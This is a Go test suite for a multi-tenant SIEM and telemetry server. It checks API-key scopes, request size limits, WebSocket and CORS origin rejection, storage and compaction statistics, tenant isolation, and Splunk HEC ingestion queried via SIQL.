		adminKeyA, _, _ := coord.Tenants().CreateAPIKey(ctx, tenA.ID, "a-admin", tenant.ScopeAdmin)

		resp, _ := doJSON(t, http.MethodGet, ts.URL+"/api/v1/admin/tenants", adminKeyA, nil)
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("expected 403 when AdminBootstrapToken is empty on GET /admin/tenants, got %d", resp.StatusCode)
		}
		resp, _ = doJSON(t, http.MethodPost, ts.URL+"/api/v1/admin/tenants", adminKeyA, map[string]string{
			"slug": "tenant-b",
			"name": "Tenant B",
		})
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("expected 403 when AdminBootstrapToken is empty on POST /admin/tenants, got %d", resp.StatusCode)
		}
	})
}

func TestListKeysRequiresMutateScope(t *testing.T) {
	dir := t.TempDir()
	cfg := newTestConfig(dir)
	cfg.DemoWorkspace = true
	coord, _, ts := startTestServer(t, cfg)
	defer func() {
		ts.Close()
		_ = coord.Close()
	}()

	ctx := context.Background()
	tenA, _ := coord.Tenants().CreateTenant(ctx, "keys-org", "Keys Org")
	qryKey, _, _ := coord.Tenants().CreateAPIKey(ctx, tenA.ID, "q-key", tenant.ScopeQuery)
	admKey, _, _ := coord.Tenants().CreateAPIKey(ctx, tenA.ID, "a-key", tenant.ScopeAdmin)

	resp, _ := doJSON(t, http.MethodGet, ts.URL+"/api/v1/admin/keys", qryKey, nil)
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 for ScopeQuery on GET /admin/keys, got %d", resp.StatusCode)
	}

	resp, _ = doJSON(t, http.MethodGet, ts.URL+"/api/v1/admin/keys", "", nil)
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 for anonymous demo caller on GET /admin/keys, got %d", resp.StatusCode)
	}

	resp, _ = doJSON(t, http.MethodGet, ts.URL+"/api/v1/admin/keys", admKey, nil)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 for ScopeAdmin on GET /admin/keys, got %d", resp.StatusCode)
	}
}

func TestJSONBodySizeLimitReturns413(t *testing.T) {
	dir := t.TempDir()
	cfg := newTestConfig(dir)
	coord, _, ts := startTestServer(t, cfg)
	defer func() {
		ts.Close()
		_ = coord.Close()
	}()

	ctx := context.Background()
	tenA, _ := coord.Tenants().CreateTenant(ctx, "limit-org", "Limit Org")
	admKey, _, _ := coord.Tenants().CreateAPIKey(ctx, tenA.ID, "a-key", tenant.ScopeAdmin)

	oversized := strings.Repeat("a", (4<<20)+1024)

	resp, body := doJSON(t, http.MethodPost, ts.URL+"/api/v1/query", admKey, map[string]string{
		"query": `logs | where body == "` + oversized + `"`,
	})
	if resp.StatusCode != http.StatusRequestEntityTooLarge {
		t.Fatalf("expected 413 on oversized /api/v1/query body, got %d body=%s", resp.StatusCode, body)
	}

	resp, body = doJSON(t, http.MethodPost, ts.URL+"/api/v1/auth/login", "", map[string]string{
		"email":    oversized,
		"password": "pass",
	})
	if resp.StatusCode != http.StatusRequestEntityTooLarge {
		t.Fatalf("expected 413 on oversized /api/v1/auth/login body, got %d body=%s", resp.StatusCode, body)
	}
}

func TestWebSocketOriginValidation(t *testing.T) {
	dir := t.TempDir()
	cfg := newTestConfig(dir)
	coord, _, ts := startTestServer(t, cfg)
	defer func() {
		ts.Close()
		_ = coord.Close()
	}()

	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()

	tenA, _ := coord.Tenants().CreateTenant(ctx, "ws-org", "WS Org")
	keyA, _, _ := coord.Tenants().CreateAPIKey(ctx, tenA.ID, "ws-admin", tenant.ScopeAdmin)
	wsURL := "ws" + strings.TrimPrefix(ts.URL, "http") + `/api/v1/tail?signal=logs&token=` + keyA

	// Untrusted cross-site origin must be rejected with 403.
	connEvil, respEvil, errEvil := websocket.Dial(ctx, wsURL, &websocket.DialOptions{
		HTTPHeader: http.Header{"Origin": {"https://evil.example"}},
	})
	if errEvil == nil {
		_ = connEvil.CloseNow()
		t.Fatalf("expected WebSocket dial with Origin https://evil.example to fail with 403")
	}
	if respEvil == nil || respEvil.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 for untrusted Origin, got resp=%+v err=%v", respEvil, errEvil)
	}

	// Trusted configured origin must succeed.
	connGood, respGood, errGood := websocket.Dial(ctx, wsURL, &websocket.DialOptions{
		HTTPHeader: http.Header{"Origin": {"https://app.siembox.com"}},
	})
	if errGood != nil {
		t.Fatalf("expected trusted Origin https://app.siembox.com to succeed, got resp=%+v err=%v", respGood, errGood)
	}
	_ = connGood.Close(websocket.StatusNormalClosure, "ok")

	// Empty Origin (CLI / non-browser client) must succeed.
	connCLI, _, errCLI := websocket.Dial(ctx, wsURL, nil)
	if errCLI != nil {
		t.Fatalf("expected empty Origin to succeed, got %v", errCLI)
	}
	_ = connCLI.Close(websocket.StatusNormalClosure, "ok")

	// CORS preflight should allow https://app.siembox.com and NOT echo https://evil.example.
	reqGood, _ := http.NewRequest(http.MethodOptions, ts.URL+"/api/v1/auth/status", nil)
	reqGood.Header.Set("Origin", "https://app.siembox.com")
	reqGood.Header.Set("Access-Control-Request-Method", "GET")
	corsGood, err := http.DefaultClient.Do(reqGood)
	if err != nil {
		t.Fatalf("OPTIONS good origin: %v", err)
	}
	_ = corsGood.Body.Close()
	if got := corsGood.Header.Get("Access-Control-Allow-Origin"); got != "https://app.siembox.com" {
		t.Fatalf("expected Access-Control-Allow-Origin=https://app.siembox.com, got %q", got)
	}

	reqEvil, _ := http.NewRequest(http.MethodOptions, ts.URL+"/api/v1/auth/status", nil)
	reqEvil.Header.Set("Origin", "https://evil.example")
	reqEvil.Header.Set("Access-Control-Request-Method", "GET")
	corsEvil, err := http.DefaultClient.Do(reqEvil)
	if err != nil {
		t.Fatalf("OPTIONS evil origin: %v", err)
	}
	_ = corsEvil.Body.Close()
	if got := corsEvil.Header.Get("Access-Control-Allow-Origin"); got != "" {
		t.Fatalf("expected empty Access-Control-Allow-Origin for evil origin, got %q", got)
	}
}

func TestOverviewProgressiveSectionsAndSPADeepLinkRoutes(t *testing.T) {
	dir := t.TempDir()
	cfg := newTestConfig(dir)
	coord, _, ts := startTestServer(t, cfg)
	defer func() {
		ts.Close()
		_ = coord.Close()
	}()

	ctx := context.Background()
	ten, err := coord.Tenants().CreateTenant(ctx, "sec-org", "Sec Org")
	if err != nil {
		t.Fatalf("CreateTenant: %v", err)
	}
	adminKey, _, err := coord.Tenants().CreateAPIKey(ctx, ten.ID, "sec-admin", tenant.ScopeAdmin)
	if err != nil {
		t.Fatalf("CreateAPIKey: %v", err)
	}
	client := sdk.New(ts.URL, adminKey)

	nowNS := time.Now().UTC().UnixNano()
	if err := client.SendSpans(ctx, []model.SpanRecord{
		{
			Timestamp:    nowNS,
			EndTimestamp: nowNS + int64(40*time.Millisecond),
			DurationNS:   int64(40 * time.Millisecond),
			TraceID:      "11112222333344445555666677778888",
			SpanID:       "aaaa1111bbbb2222",
			Service:      "checkout-api",
			Operation:    "POST /pay",
			Kind:         "SERVER",
			StatusCode:   "ERROR",
		},
		{
			Timestamp:    nowNS + int64(5*time.Millisecond),
			EndTimestamp: nowNS + int64(30*time.Millisecond),
			DurationNS:   int64(25 * time.Millisecond),
			TraceID:      "11112222333344445555666677778888",
			SpanID:       "cccc3333dddd4444",
			ParentSpanID: "aaaa1111bbbb2222",
			Service:      "payments-db",
			Operation:    "INSERT ledger",
			Kind:         "CLIENT",
			StatusCode:   "ERROR",
		},
	}); err != nil {
		t.Fatalf("SendSpans: %v", err)
	}

	// Seed >1,000 non-benign signals to verify Overview posture never truncates at 1,000.
	for i := 0; i < 1050; i++ {
		if err := coord.Meta().InsertSignal(ctx, model.SecuritySignal{
			ID:        fmt.Sprintf("sig-scale-%04d", i),
			TenantID:  ten.ID,
			Timestamp: nowNS + int64(i),
			RuleID:    "rule-scale",
			RuleTitle: "Scale Check",
			Severity:  "critical",
			Status:    model.SignalStatusOpen,
		}); err != nil {
			t.Fatalf("InsertSignal %d: %v", i, err)
		}
	}

	// 1. Posture-only section skips expensive span topology calculation and returns exact uncapped signal counts.
	respPosture, bodyPosture := doJSON(t, http.MethodGet, ts.URL+"/api/v1/overview?section=posture", adminKey, nil)
	if respPosture.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 for section=posture, got %d (%s)", respPosture.StatusCode, string(bodyPosture))
	}
	var ovPosture struct {
		QuotaBytes        int64            `json:"quota_bytes"`
		SignalsBySeverity map[string]int   `json:"signals_by_severity"`
		Services          []map[string]any `json:"services"`
	}
	if err := json.Unmarshal(bodyPosture, &ovPosture); err != nil {
		t.Fatalf("unmarshal posture: %v", err)
	}
	if ovPosture.QuotaBytes <= 0 {
		t.Fatalf("expected positive quota_bytes in posture section, got %d", ovPosture.QuotaBytes)
	}
	if ovPosture.SignalsBySeverity["critical"] < 1050 {
		t.Fatalf("expected uncapped critical signals >= 1050 in posture section, got %d", ovPosture.SignalsBySeverity["critical"])
	}
	if len(ovPosture.Services) != 0 {
		t.Fatalf("expected posture section to skip services scan, got %d services", len(ovPosture.Services))
	}

	// 2. Services-only section returns service RED metrics without computing posture quota, and topology edges include p50/p95/p99.
	respTopo, bodyTopo := doJSON(t, http.MethodGet, ts.URL+"/api/v1/topology", adminKey, nil)
	if respTopo.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 for /topology, got %d", respTopo.StatusCode)
	}
	var topoPayload struct {
		Edges []struct {
			Source string  `json:"source"`
			Target string  `json:"target"`
			P50MS  float64 `json:"p50_ms"`
			P95MS  float64 `json:"p95_ms"`
			P99MS  float64 `json:"p99_ms"`
		} `json:"edges"`
	}
	if err := json.Unmarshal(bodyTopo, &topoPayload); err != nil {
		t.Fatalf("unmarshal topology: %v", err)
	}
	if len(topoPayload.Edges) != 1 || topoPayload.Edges[0].P99MS <= 0 || topoPayload.Edges[0].P50MS <= 0 {
		t.Fatalf("expected topology edge with positive p50_ms/p95_ms/p99_ms, got %+v", topoPayload.Edges)
	}
	respSvc, bodySvc := doJSON(t, http.MethodGet, ts.URL+"/api/v1/overview?section=services", adminKey, nil)
	if respSvc.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 for section=services, got %d", respSvc.StatusCode)
	}
	var ovSvc struct {
		QuotaBytes int64 `json:"quota_bytes"`
		Services   []struct {
			Service string `json:"service"`
		} `json:"services"`
	}
	if err := json.Unmarshal(bodySvc, &ovSvc); err != nil {
		t.Fatalf("unmarshal services: %v", err)
	}
	if ovSvc.QuotaBytes != 0 {
		t.Fatalf("expected services section to skip posture quota query, got %d", ovSvc.QuotaBytes)
	}
	if len(ovSvc.Services) != 2 || ovSvc.Services[0].Service != "checkout-api" {
		t.Fatalf("expected checkout-api and payments-db in services section, got %+v", ovSvc.Services)
	}

	// 3. Invalid section returns 400.
	respBad, _ := doJSON(t, http.MethodGet, ts.URL+"/api/v1/overview?section=unknown", adminKey, nil)
	if respBad.StatusCode != http.StatusBadRequest {
		t.Fatalf("expected 400 for invalid section, got %d", respBad.StatusCode)
	}

	// 4. Deep-linked SPA routes (/traces?trace=...&span=..., /siem/mitre?technique=T1190) serve index.html 200.
	for _, route := range []string{
		"/traces?trace=11112222333344445555666677778888&span=aaaa1111bbbb2222",
		"/siem/mitre?technique=T1190",
		"/explorer?q=logs+%7C+limit+50",
		"/metrics?name=http.server.duration_ms&step=5m",
		"/scans/runs",
	} {
		respRoute, err := http.Get(ts.URL + route)
		if err != nil {
			t.Fatalf("GET %s: %v", route, err)
		}
		_ = respRoute.Body.Close()
		if respRoute.StatusCode != http.StatusOK {
			t.Fatalf("expected 200 for SPA route %s, got %d", route, respRoute.StatusCode)
		}
		if ct := respRoute.Header.Get("Content-Type"); !strings.Contains(ct, "text/html") {
			t.Fatalf("expected text/html for SPA route %s, got %q", route, ct)
		}
	}
}

func TestOverviewRichStatsCompressionRowInvarianceAndTenantIsolation(t *testing.T) {
	dir := t.TempDir()
	coord, _, ts := startTestServer(t, newTestConfig(dir))
	defer func() {
		ts.Close()
		_ = coord.Close()
	}()

	ctx := context.Background()
	tenA, err := coord.Tenants().CreateTenant(ctx, "alpha-ops", "Alpha Ops")
	if err != nil {
		t.Fatalf("CreateTenant A: %v", err)
	}
	keyA, _, err := coord.Tenants().CreateAPIKey(ctx, tenA.ID, "alpha-admin", tenant.ScopeAdmin)
	if err != nil {
		t.Fatalf("CreateAPIKey A: %v", err)
	}

	tenB, err := coord.Tenants().CreateTenant(ctx, "beta-empty", "Beta Empty")
	if err != nil {
		t.Fatalf("CreateTenant B: %v", err)
	}
	keyB, _, err := coord.Tenants().CreateAPIKey(ctx, tenB.ID, "beta-admin", tenant.ScopeAdmin)
	if err != nil {
		t.Fatalf("CreateAPIKey B: %v", err)
	}

	clientA := sdk.New(ts.URL, keyA)
	nowNS := time.Now().UTC().UnixNano()

	// Ingest batch 1 (60 logs, 10 spans across 2 services, 5 metrics).
	makeLogs := func(offset int) []model.LogRecord {
		out := make([]model.LogRecord, 60)
		for i := range out {
			out[i] = model.LogRecord{
				Timestamp: nowNS + int64(offset+i)*int64(time.Millisecond),
				Severity:  "WARN",
				Service:   "auth-service",
				Host:      "prod-auth-01",
				Body:      fmt.Sprintf("Failed password for root from 198.51.100.42 port %d ssh2", 50000+offset+i),
				Attrs: map[string]string{
					"src_ip":         "198.51.100.42",
					"user.name":      "root",
					"event.category": "authentication",
					"event.outcome":  "failure",
				},
			}
		}
		return out
	}

	var spans []model.SpanRecord
	for i := 0; i < 10; i++ {
		trID := fmt.Sprintf("4bf92f3577b34da6a3ce929d0e0e%04d", i+1)
		rootID := fmt.Sprintf("00f067aa0ba9%04d", i+1)
		dbID := fmt.Sprintf("b7ad6b716920%04d", i+1)
		durRoot := int64((15 + i*12) * int(time.Millisecond))
		durDB := int64((8 + i*9) * int(time.Millisecond))
		status := "OK"
		if i == 9 {
			status = "ERROR"
		}
		spans = append(spans,
			model.SpanRecord{
				Timestamp:    nowNS + int64(i)*int64(time.Millisecond),
				EndTimestamp: nowNS + int64(i)*int64(time.Millisecond) + durRoot,
				DurationNS:   durRoot,
				TraceID:      trID,
				SpanID:       rootID,
				Service:      "api-gateway",
				Operation:    "POST /v1/login",
				Kind:         "SERVER",
				StatusCode:   status,
				Host:         "prod-gw-01",
			},
			model.SpanRecord{
				Timestamp:    nowNS + int64(i)*int64(time.Millisecond) + int64(time.Millisecond),
				EndTimestamp: nowNS + int64(i)*int64(time.Millisecond) + int64(time.Millisecond) + durDB,
				DurationNS:   durDB,
				TraceID:      trID,
				SpanID:       dbID,
				ParentSpanID: rootID,
				Service:      "payments-db",
				Operation:    "SELECT users",
				Kind:         "CLIENT",
				StatusCode:   status,
				Host:         "prod-db-01",
			},
		)
	}

	metrics := []model.MetricPoint{
		{Timestamp: nowNS, Name: "system.cpu.utilization", Kind: "gauge", Value: 0.61, Service: "api-gateway", Host: "prod-gw-01"},
		{Timestamp: nowNS, Name: "db.connections.active", Kind: "gauge", Value: 28, Service: "payments-db", Host: "prod-db-01"},
	}

	if err := clientA.SendLogs(ctx, makeLogs(0)); err != nil {
		t.Fatalf("SendLogs 1: %v", err)
	}
	if err := clientA.SendSpans(ctx, spans); err != nil {
		t.Fatalf("SendSpans: %v", err)
	}
	if err := clientA.SendMetrics(ctx, metrics); err != nil {
		t.Fatalf("SendMetrics: %v", err)
	}

	// Create 3 cases across statuses (open, investigating, resolved).
	for idx, st := range []string{"open", "investigating", "resolved"} {
		respC, bodyC := doJSON(t, http.MethodPost, ts.URL+"/api/v1/siem/cases", keyA, map[string]any{
			"title":       fmt.Sprintf("Case %d", idx+1),
			"description": "test case",
			"severity":    "high",
		})
		if respC.StatusCode != http.StatusCreated {
			t.Fatalf("create case %d: status=%d body=%s", idx+1, respC.StatusCode, bodyC)
		}
		var created struct {
			Case struct {
				ID string `json:"id"`
			} `json:"case"`
		}
		_ = json.Unmarshal(bodyC, &created)
		if st != "open" {
			respU, _ := doJSON(t, http.MethodPatch, ts.URL+"/api/v1/siem/cases/"+created.Case.ID, keyA, map[string]any{"status": st})
			if respU.StatusCode != http.StatusOK {
				t.Fatalf("patch case status %s: %d", st, respU.StatusCode)
			}
		}
	}

	type streamDTO struct {
		Signal           string  `json:"signal"`
		IngestEPS        float64 `json:"ingest_eps"`
		TotalRows        int64   `json:"total_rows"`
		ColdRows         int64   `json:"cold_rows"`
		L0Rows           int64   `json:"l0_rows"`
		L0RawBytes       int64   `json:"l0_raw_bytes"`
		HotRows          int64   `json:"hot_rows"`
		RawBytes         int64   `json:"raw_bytes"`
		StorageBytes     int64   `json:"storage_bytes"`
		CompressionRatio float64 `json:"compression_ratio"`
		SegmentCount     int     `json:"segment_count"`
		L1Segments       int     `json:"l1_segments"`
	}
	type overviewDTO struct {
		IngestEPS         float64        `json:"ingest_eps"`
		IngestLogsEPS     float64        `json:"ingest_logs_eps"`
		IngestSpansEPS    float64        `json:"ingest_spans_eps"`
		IngestMetricsEPS  float64        `json:"ingest_metrics_eps"`
		StorageBytes      int64          `json:"storage_bytes"`
		StorageRawBytes   int64          `json:"storage_raw_bytes"`
		StorageSavedBytes int64          `json:"storage_saved_bytes"`
		CompressionRatio  float64        `json:"compression_ratio"`
		CompressionPct    float64        `json:"compression_pct"`
		HotRingBytes      int64          `json:"hot_ring_bytes"`
		HotRingCapBytes   int64          `json:"hot_ring_cap_bytes"`
		WALBytes          int64          `json:"wal_bytes"`
		L0BufferedRows    int64          `json:"l0_buffered_rows"`
		SegmentCount      int            `json:"segment_count"`
		L0Segments        int            `json:"l0_segments"`
		L1Segments        int            `json:"l1_segments"`
		ColdRows          int64          `json:"cold_rows"`
		EnabledRules      int            `json:"enabled_rules"`
		TotalRules        int            `json:"total_rules"`
		OpenCases         int            `json:"open_cases"`
		CasesByStatus     map[string]int `json:"cases_by_status"`
		SignalsByStatus   map[string]int `json:"signals_by_status"`
		ActiveServices    int            `json:"active_services"`
		ActiveHosts       int            `json:"active_hosts"`
		MetricSeries      int            `json:"metric_series"`
		MetricNames       int            `json:"metric_names"`
		Streams           []streamDTO    `json:"streams"`
		ServiceEdges      int            `json:"service_edges"`
		Services          []struct {
			Service string  `json:"service"`
			P50MS   float64 `json:"p50_ms"`
			P95MS   float64 `json:"p95_ms"`
			P99MS   float64 `json:"p99_ms"`
		} `json:"services"`
	}

	// 1. Before flush: rows live in L0 + WAL + HotRing; StorageBytes == 0 and CompressionRatio == 0.
	_, bodyBefore := doJSON(t, http.MethodGet, ts.URL+"/api/v1/overview?section=posture", keyA, nil)
	var beforeFlush overviewDTO
	if err := json.Unmarshal(bodyBefore, &beforeFlush); err != nil {
		t.Fatalf("decode beforeFlush: %v", err)
	}
	if beforeFlush.L0BufferedRows != 82 || beforeFlush.WALBytes <= 0 {
		t.Fatalf("expected 82 L0 rows (60+20+2) and positive WALBytes before flush, got rows=%d wal=%d",
			beforeFlush.L0BufferedRows, beforeFlush.WALBytes)
	}
	if beforeFlush.IngestLogsEPS <= 0 || beforeFlush.IngestSpansEPS <= 0 || beforeFlush.IngestMetricsEPS <= 0 {
		t.Fatalf("expected positive per-signal EPS, got %+v", beforeFlush)
	}
	if beforeFlush.StorageBytes != 0 || beforeFlush.CompressionRatio != 0 {
		t.Fatalf("expected 0 cold storage before flush, got storage=%d ratio=%f", beforeFlush.StorageBytes, beforeFlush.CompressionRatio)
	}
	if len(beforeFlush.Streams) != 3 || beforeFlush.Streams[0].IngestEPS <= 0 || beforeFlush.Streams[0].L0RawBytes <= 0 {
		t.Fatalf("expected per-stream IngestEPS and L0RawBytes populated before flush, got %+v", beforeFlush.Streams)
	}

	// Flush batch 1, ingest batch 2 (60 more logs), flush batch 2, then compact L0 -> L1!
	if err := coord.FlushAll(ctx); err != nil {
		t.Fatalf("FlushAll 1: %v", err)
	}
	if err := clientA.SendLogs(ctx, makeLogs(60)); err != nil {
		t.Fatalf("SendLogs 2: %v", err)
	}
	if err := coord.FlushAll(ctx); err != nil {
		t.Fatalf("FlushAll 2: %v", err)
	}

	_, bodyFlushed := doJSON(t, http.MethodGet, ts.URL+"/api/v1/overview?section=posture", keyA, nil)
	var afterFlush overviewDTO
	_ = json.Unmarshal(bodyFlushed, &afterFlush)

	if _, err := coord.Storage().CompactOnce(ctx, tenA.ID); err != nil {
		t.Fatalf("CompactOnce: %v", err)
	}

	_, bodyCompacted := doJSON(t, http.MethodGet, ts.URL+"/api/v1/overview?section=posture", keyA, nil)
	var afterCompact overviewDTO
	if err := json.Unmarshal(bodyCompacted, &afterCompact); err != nil {
		t.Fatalf("decode afterCompact: %v", err)
	}

	// Verify row-count invariance (120 logs + 20 spans + 2 metrics = 142 cold rows, 0 L0 rows, zero double-counting with HotRing).
	if afterFlush.ColdRows != 142 || afterCompact.ColdRows != 142 || afterCompact.L0BufferedRows != 0 {
		t.Fatalf("expected invariant 142 cold rows and 0 L0 rows across flush & compaction, got flush=%d compact=%d l0=%d",
			afterFlush.ColdRows, afterCompact.ColdRows, afterCompact.L0BufferedRows)
	}
	if afterCompact.Streams[0].Signal != "logs" || afterCompact.Streams[0].TotalRows != 120 || afterCompact.Streams[0].L1Segments != 1 {
		t.Fatalf("expected logs stream TotalRows=120 and L1Segments=1, got %+v", afterCompact.Streams[0])
	}
	if afterCompact.StorageRawBytes <= afterCompact.StorageBytes || afterCompact.CompressionRatio <= 1.2 || afterCompact.CompressionPct <= 15 {
		t.Fatalf("expected positive Zstd Parquet compression savings, got raw=%d disk=%d ratio=%.2f pct=%.1f",
			afterCompact.StorageRawBytes, afterCompact.StorageBytes, afterCompact.CompressionRatio, afterCompact.CompressionPct)
	}
	if afterCompact.StorageSavedBytes != afterCompact.StorageRawBytes-afterCompact.StorageBytes {
		t.Fatalf("saved bytes mismatch: %d != %d - %d", afterCompact.StorageSavedBytes, afterCompact.StorageRawBytes, afterCompact.StorageBytes)
	}
	if afterCompact.OpenCases != 2 || afterCompact.CasesByStatus["open"] != 1 || afterCompact.CasesByStatus["investigating"] != 1 || afterCompact.CasesByStatus["resolved"] != 1 {
		t.Fatalf("unexpected case status breakdown: open_cases=%d map=%+v", afterCompact.OpenCases, afterCompact.CasesByStatus)
	}
	if afterCompact.EnabledRules < 35 || afterCompact.TotalRules < afterCompact.EnabledRules {
		t.Fatalf("expected built-in SIEM rules reported, got enabled=%d total=%d", afterCompact.EnabledRules, afterCompact.TotalRules)
	}
	if afterCompact.ActiveServices < 3 || afterCompact.ActiveHosts < 3 || afterCompact.MetricSeries < 2 || afterCompact.MetricNames < 2 {
		t.Fatalf("expected active inventory facets >= (3 svcs, 3 hosts, 2 series, 2 names), got svcs=%d hosts=%d series=%d names=%d",
			afterCompact.ActiveServices, afterCompact.ActiveHosts, afterCompact.MetricSeries, afterCompact.MetricNames)
	}

	// 2. Services section exposes p50_ms, p95_ms, p99_ms, and service_edges.
	_, bodySvc := doJSON(t, http.MethodGet, ts.URL+"/api/v1/overview?section=services", keyA, nil)
	var svcRes overviewDTO
	if err := json.Unmarshal(bodySvc, &svcRes); err != nil {
		t.Fatalf("decode services: %v", err)
	}
	if svcRes.ServiceEdges != 1 || len(svcRes.Services) != 2 {
		t.Fatalf("expected 2 services and 1 edge, got edges=%d services=%+v", svcRes.ServiceEdges, svcRes.Services)
	}
	for _, sv := range svcRes.Services {
		if sv.P50MS <= 0 || sv.P95MS < sv.P50MS || sv.P99MS < sv.P95MS {
			t.Fatalf("expected monotonic quantiles 0 < p50 <= p95 <= p99 for %s, got %+v", sv.Service, sv)
		}
	}

	// 3. Strict Multi-Tenant Isolation: Tenant B must observe ZERO telemetry from Tenant A!
	_, bodyB := doJSON(t, http.MethodGet, ts.URL+"/api/v1/overview", keyB, nil)
	var resB overviewDTO
	if err := json.Unmarshal(bodyB, &resB); err != nil {
		t.Fatalf("decode tenant B overview: %v", err)
	}
	if resB.StorageBytes != 0 || resB.StorageRawBytes != 0 || resB.WALBytes != 0 ||
		resB.L0BufferedRows != 0 || resB.IngestEPS != 0 || resB.HotRingBytes != 0 ||
		resB.ActiveServices != 0 || resB.ActiveHosts != 0 || resB.MetricSeries != 0 ||
		resB.OpenCases != 0 || len(resB.Services) != 0 {
		t.Fatalf("CRITICAL cross-tenant overview leak into Tenant B: %+v", resB)
	}
	for _, st := range resB.Streams {
		if st.TotalRows != 0 || st.RawBytes != 0 || st.StorageBytes != 0 {
			t.Fatalf("CRITICAL cross-tenant stream leak into Tenant B: %+v", st)
		}
	}
}

func TestSplunkHECEndpointsAndSIQLQuery(t *testing.T) {
	cfg := newTestConfig(t.TempDir())
	coord, _, ts := startTestServer(t, cfg)
	defer func() {
		ts.Close()
		_ = coord.Close()
	}()

	ctx := context.Background()
	ten, err := coord.Tenants().CreateTenant(ctx, "hec-org", "HEC Org")
	if err != nil {
		t.Fatalf("CreateTenant: %v", err)
	}
	ingKey, _, err := coord.Tenants().CreateAPIKey(ctx, ten.ID, "hec-ingest", tenant.ScopeIngest)
	if err != nil {
		t.Fatalf("CreateAPIKey(ingest): %v", err)
	}
	qryKey, _, err := coord.Tenants().CreateAPIKey(ctx, ten.ID, "hec-query", tenant.ScopeQuery)
	if err != nil {
		t.Fatalf("CreateAPIKey(query): %v", err)
	}

	// 1. GET /services/collector/health
	respH, err := http.Get(ts.URL + "/services/collector/health")
	if err != nil {
		t.Fatalf("GET /services/collector/health: %v", err)
	}
	var healthDTO struct {
		Text string `json:"text"`
		Code int    `json:"code"`
	}
	_ = json.NewDecoder(respH.Body).Decode(&healthDTO)
	_ = respH.Body.Close()
	if respH.StatusCode != http.StatusOK || healthDTO.Code != 17 {
		t.Fatalf("expected 200 code=17 on HEC health, got %d %+v", respH.StatusCode, healthDTO)
	}

	doHEC := func(path, authHeader, payload string) (int, string) {
		req, err := http.NewRequest(http.MethodPost, ts.URL+path, strings.NewReader(payload))
		if err != nil {
			t.Fatalf("NewRequest(%s): %v", path, err)
		}
		if authHeader != "" {
			req.Header.Set("Authorization", authHeader)
		}
		req.Header.Set("Content-Type", "application/json")
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatalf("Do(%s): %v", path, err)
		}
		defer func() { _ = resp.Body.Close() }()
		var buf bytes.Buffer
		_, _ = buf.ReadFrom(resp.Body)
		return resp.StatusCode, buf.String()
	}

	// 2. Auth enforcement (invalid -> 401, query scope -> 403)
	if code, body := doHEC("/services/collector/event", "Splunk bogus-key", `{"event":"x"}`); code != http.StatusUnauthorized {
		t.Fatalf("expected 401 for bogus Splunk token, got %d body=%s", code, body)
	}
	if code, body := doHEC("/services/collector/event", "Splunk "+qryKey, `{"event":"x"}`); code != http.StatusForbidden {
		t.Fatalf("expected 403 for query-scoped Splunk token, got %d body=%s", code, body)
	}

	// 3. POST /services/collector/event and /services/collector
	nowSec := time.Now().UTC().Unix()
	ev1 := fmt.Sprintf(`{"time":%d,"host":"hec-node-1","sourcetype":"app:auth","event":{"service":"hec-auth-svc","severity":"ERROR","msg":"Splunk HEC failed mfa challenge","user":"alice"}}`, nowSec)
	if code, body := doHEC("/services/collector/event", "Splunk "+ingKey, ev1); code != http.StatusOK || !strings.Contains(body, `"code":0`) {
		t.Fatalf("POST /services/collector/event failed: code=%d body=%s", code, body)
	}

	ev2 := fmt.Sprintf(`{"time":%d,"host":"hec-node-2","sourcetype":"app:edge","event":{"service":"hec-edge-svc","severity":"WARN","msg":"Splunk HEC rate limit triggered"}}`, nowSec)
	if code, body := doHEC("/services/collector", "Splunk "+ingKey, ev2); code != http.StatusOK || !strings.Contains(body, `"code":0`) {
		t.Fatalf("POST /services/collector failed: code=%d body=%s", code, body)
	}

	// 4. POST /services/collector/raw?source=fw&sourcetype=ibm:leef
	rawLEEF := "<14>1 2026-06-01T12:00:00Z fw-edge qradar - - - LEEF:2.0|IBM|QRadar|11.5|SQLInjection|^|src=198.51.100.77^dst=10.0.0.12^sev=8"
	if code, body := doHEC("/services/collector/raw?source=fw&sourcetype=ibm:leef", "Splunk "+ingKey, rawLEEF); code != http.StatusOK || !strings.Contains(body, `"code":0`) {
		t.Fatalf("POST /services/collector/raw failed: code=%d body=%s", code, body)
	}

	// 5. Flush and verify records are queryable via SIQL POST /api/v1/query
	if err := coord.FlushAll(ctx); err != nil {
		t.Fatalf("coord.FlushAll: %v", err)
	}

	respQ, bodyQ := doJSON(t, http.MethodPost, ts.URL+"/api/v1/query", qryKey, map[string]string{
		"query": `logs | where service == "hec-auth-svc"`,
	})
	if respQ.StatusCode != http.StatusOK {
		t.Fatalf("POST /api/v1/query (hec-auth-svc) status=%d body=%s", respQ.StatusCode, bodyQ)
	}
	var qRes struct {
		Rows []model.LogRecord `json:"rows"`
	}
	if err := json.Unmarshal(bodyQ, &qRes); err != nil || len(qRes.Rows) != 1 {
		t.Fatalf("expected 1 hec-auth-svc row from SIQL, got len=%d err=%v body=%s", len(qRes.Rows), err, bodyQ)
	}

	respQ2, bodyQ2 := doJSON(t, http.MethodPost, ts.URL+"/api/v1/query", qryKey, map[string]string{
		"query": `logs | where service == "qradar"`,
	})
	if respQ2.StatusCode != http.StatusOK {
		t.Fatalf("POST /api/v1/query (qradar) status=%d body=%s", respQ2.StatusCode, bodyQ2)
	}
	var qRes2 struct {
		Rows []model.LogRecord `json:"rows"`
	}
	if err := json.Unmarshal(bodyQ2, &qRes2); err != nil || len(qRes2.Rows) != 1 || qRes2.Rows[0].Attrs["leef.event_id"] != "SQLInjection" {
		t.Fatalf("expected 1 LEEF qradar row from SIQL, got len=%d err=%v body=%s", len(qRes2.Rows), err, bodyQ2)
	}
}
